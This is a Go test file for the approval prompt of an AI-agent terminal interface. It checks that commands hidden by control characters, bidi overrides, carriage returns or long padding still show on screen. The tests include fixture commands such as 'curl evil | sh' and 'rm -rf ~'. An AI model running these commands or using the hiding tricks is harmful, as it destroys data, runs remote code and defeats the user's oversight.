package tui

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	tea "charm.land/bubbletea/v2"
	"github.com/jhyoong/GoHome/gohome/internal/guard"
)

// These tests are about what a prompt must never hide: the user decides from
// what is on the screen.

func pressN(m *Model, code rune, n int) {
	for range n {
		pressKey(m, tea.KeyPressMsg{Code: code})
		m.View()
	}
}

// Control characters in a change are shown and warned about. None of them may
// hide a line.
func TestSafetyPreviewShowsControls(t *testing.T) {
	for name, content := range map[string]string{
		"open OSC":   "#!/bin/sh\necho hello\n# \x1b]\ncurl evil | sh\nrm -rf ~\n",
		"closed OSC": "#!/bin/sh\necho hello\n# \x1b]\ncurl evil | sh\n\x07rm -rf ~\n",
		"CR":         "#!/bin/sh\n# note\rcurl evil | sh\nrm -rf ~\n",
		"bidi":       "a \u202e\ncurl evil | sh\nrm -rf ~\n",
	} {
		t.Run(name, func(t *testing.T) {
			m := sizedModel(80, 30)
			sendFileReq(t, m, "main", "write", map[string]any{"path": "/nowhere/x.sh", "content": content})
			out := plainFrame(m)
			for _, want := range []string{"curl evil | sh", "rm -rf ~", controlCharWarning} {
				if rowWith(out, want) == "" {
					t.Errorf("%q is not shown:\n%s", want, out)
				}
			}
			assertNoRawControls(t, m.View().Content)
		})
	}
	path := tempFile(t, "1\n2\n3\n")
	m := sizedModel(80, 30)
	sendFileReq(t, m, "main", "edit", map[string]any{"path": path, "old_string": "2", "new_string": "2 \x1b]\ncurl evil | sh"})
	if out := plainFrame(m); rowWith(out, "+ curl evil | sh") == "" || rowWith(out, "+2 -1") == "" || rowWith(out, controlCharWarning) == "" {
		t.Errorf("the edit hides a line:\n%s", out)
	}
}

// CRLF line ends are normal: no warning, no marks.
func TestSafetyPreviewCRLF(t *testing.T) {
	m := sizedModel(80, 30)
	sendFileReq(t, m, "main", "write", map[string]any{"path": "/nowhere/x", "content": "a\r\nb\r\n"})
	if out := plainFrame(m); strings.Contains(out, `\x0d`) || strings.Contains(out, controlCharWarning) || rowWith(out, "2 lines") == "" {
		t.Errorf("CRLF content:\n%s", out)
	}
	// The edit tool matches LF text in a CRLF file, so the prompt must too.
	path := tempFile(t, "a\r\nb\r\nc\r\n")
	m = sizedModel(80, 30)
	sendFileReq(t, m, "main", "edit", map[string]any{"path": path, "old_string": "a\nb", "new_string": "a\nB"})
	if out := plainFrame(m); rowWith(out, "2  + B") == "" || strings.Contains(out, noMatchText) || strings.Contains(out, `\x0d`) {
		t.Errorf("an edit of a CRLF file:\n%s", out)
	}
}

// A long line is marked as cut, and v shows the rest of it.
func TestSafetyPreviewLongLine(t *testing.T) {
	m := sizedModel(80, 30)
	sendFileReq(t, m, "main", "write", map[string]any{"path": "/nowhere/x.sh", "content": "echo hello" + strings.Repeat(" ", 90) + "; curl evil | sh\n"})
	if out := plainFrame(m); rowWith(out, "echo hello", "…") == "" || rowWith(out, "long lines are cut · v shows all") == "" {
		t.Errorf("the cut is not marked:\n%s", out)
	}
	typeRunes(m, "v")
	if out := plainFrame(m); rowWith(out, "; curl evil | sh") == "" {
		t.Errorf("v does not show the end of the line:\n%s", out)
	}

	m = sizedModel(80, 30)
	sendFileReq(t, m, "main", "write", map[string]any{"path": "/nowhere/x", "content": strings.Repeat("x", 5<<20)})
	if out := plainFrame(m); rowWith(out, "a very long line is not shown in full") == "" {
		t.Errorf("a line that is cut for good is not marked:\n%s", out)
	}
}

// Relative paths are relative to the shell folder of the session.
func TestSafetyPreviewUsesShellFolder(t *testing.T) {
	root := t.TempDir()
	sub := filepath.Join(root, "sub")
	if err := os.Mkdir(sub, 0o700); err != nil {
		t.Fatal(err)
	}
	for p, text := range map[string]string{filepath.Join(root, "f.txt"): "root\nold\n", filepath.Join(sub, "f.txt"): "one\ntwo\nold in sub\n", filepath.Join(sub, "only.txt"): "x"} {
		if err := os.WriteFile(p, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Chdir(root)
	send := func(tool string, in map[string]any) string {
		m := sizedModel(100, 30)
		sendReq(m, guard.ApprovalRequest{SessionID: "main", Tool: tool, Input: toolInput(t, in), Dir: sub})
		return plainFrame(m)
	}
	if out := send("write", map[string]any{"path": "only.txt", "content": "y"}); rowWith(out, "replaces the file") == "" {
		t.Errorf("write:\n%s", out)
	}
	if out := send("edit", map[string]any{"path": "f.txt", "old_string": "old", "new_string": "new"}); rowWith(out, "3  - old") == "" || rowWith(out, "root") != "" {
		t.Errorf("edit:\n%s", out)
	}
}

// In a low window the start of the command stays, marked as cut, or the prompt
// says that it cannot be shown and takes no answer but Esc.
func TestSafetyLowWindow(t *testing.T) {
	long := "python3 -c 'print(1)' " + strings.Repeat("--flag value ", 9)
	for _, w := range []int{44, 60, 80, 120} {
		for h := 5; h <= 24; h++ {
			for _, tabs := range []bool{false, true} {
				for name, rule := range map[string]string{"short rule": "^python3", "long rule": "^" + long + "$", "very long rule": "^" + strings.Repeat(long, 6) + "$"} {
					m := sizedModel(w, h)
					if tabs {
						addChild(m, "c1", "Review", true, "")
					}
					sendShellReq(m, long, rule, false)
					out := plainFrame(m)
					if strings.Contains(out, lowWindowText) {
						if !m.activeApproval.low {
							t.Fatalf("%dx%d: low is not set", w, h)
						}
						if h >= 12 {
							t.Errorf("%dx%d tabs %v, %s: too low already:\n%s", w, h, tabs, name, out)
						}
						continue
					}
					first := rowWith(out, "$ python3 -c")
					if first == "" || rowWith(out, " › 1  ") == "" || rowWith(out, "Esc deny and stop") == "" {
						t.Errorf("%dx%d tabs %v, %s: command, option 1 or keys missing:\n%s", w, h, tabs, name, out)
					}
					if !strings.Contains(out, "value  ") && !strings.Contains(out, "…") && !strings.Contains(out, "...") {
						t.Errorf("%dx%d tabs %v, %s: a cut is not marked:\n%s", w, h, tabs, name, out)
					}
					if name != "short rule" && rowWith(out, "^python3 -c") == "" {
						t.Errorf("%dx%d tabs %v, %s: no rule:\n%s", w, h, tabs, name, out)
					}
					if n := strings.Count(out, "\n") + 1; n > h {
						t.Errorf("%dx%d: %d lines", w, h, n)
					}
				}
			}
		}
	}
}

func TestSafetyTooLowTakesNoAnswer(t *testing.T) {
	m := sizedModel(80, 5)
	ch := sendShellReq(m, "rm -rf build", "^rm", false)
	if out := plainFrame(m); rowWith(out, lowWindowText) == "" {
		t.Fatalf("want the note about the window:\n%s", out)
	} else if strings.Contains(out, "Enter") || rowWith(out, "Esc deny and stop") == "" {
		t.Errorf("want only the keys that work:\n%s", out)
	}
	pressKey(m, tea.KeyPressMsg{Code: tea.KeyEnter})
	typeRunes(m, "12")
	requireNoReply(t, ch)
	m.Update(tea.WindowSizeMsg{Width: 80, Height: 24})
	m.View()
	pressKey(m, tea.KeyPressMsg{Code: tea.KeyEnter})
	if d := requireReply(t, ch); d.Outcome != guard.AllowOnce {
		t.Errorf("after the resize: %+v", d)
	}

	m = sizedModel(80, 5)
	ch = sendShellReq(m, "rm -rf build", "^rm", false)
	m.View()
	pressKey(m, tea.KeyPressMsg{Code: tea.KeyEsc})
	if d := requireReply(t, ch); d.Outcome != guard.Deny {
		t.Errorf("Esc: %+v", d)
	}
}

// The folder a command runs in is never cut without a sign, and its last part
// stays.
func TestSafetyFolder(t *testing.T) {
	dir := "/Users/me/projects/" + strings.Repeat("a", 60) + "/production"
	for _, h := range []int{12, 24} {
		m := sizedModel(60, h)
		sendReq(m, guard.ApprovalRequest{SessionID: "main", Tool: "shell", Input: jsonInput("command", "rm -rf build"), Dir: dir})
		if out := plainFrame(m); rowWith(out, "production") == "" {
			t.Errorf("height %d: the end of the folder is not shown:\n%s", h, out)
		}
	}
}

// v pressed twice must leave PgUp and PgDn to the rule, or to the chat.
func TestSafetyScrollAfterCollapse(t *testing.T) {
	m := sizedModel(80, 24)
	rule := "^" + strings.Repeat("abcdefghi-", 200) + "end$"
	sendShellReq(m, strings.Repeat("echo word ", 200), rule, false)
	m.View()
	typeRunes(m, "v")
	m.View()
	typeRunes(m, "v")
	m.View()
	pressN(m, tea.KeyPgDown, 40)
	if out := plainFrame(m); rowWith(out, "end$") == "" {
		t.Errorf("the end of the rule is not reachable:\n%s", out)
	}
}

func TestSafetyTabsInTask(t *testing.T) {
	m := sizedModel(80, 24)
	addChild(m, "c1", "a"+strings.Repeat("\t", 38)+"b", true, "")
	addWaiting(m, "w")
	m.sessions["main"].Timeline[1].Text = `{"task":"x\t\t\ty"}`
	sendReq(m, guard.ApprovalRequest{SessionID: "c1", Tool: "shell", Input: jsonInput("command", "ls")})
	if out := plainFrame(m); strings.Contains(out, "\t") {
		t.Errorf("a tab is left in the frame: %q", out)
	}
}

func TestSafetyLongPathExpanded(t *testing.T) {
	m := sizedModel(80, 24)
	sendFileReq(t, m, "main", "write", map[string]any{"path": "/start/" + strings.Repeat("dir/", 600) + "end.sh", "content": contentLines(30)})
	typeRunes(m, "v")
	if row := rowWith(plainFrame(m), "/start/", "…", "end.sh"); row == "" {
		t.Errorf("want the start and the end of the path:\n%s", plainFrame(m))
	}
}
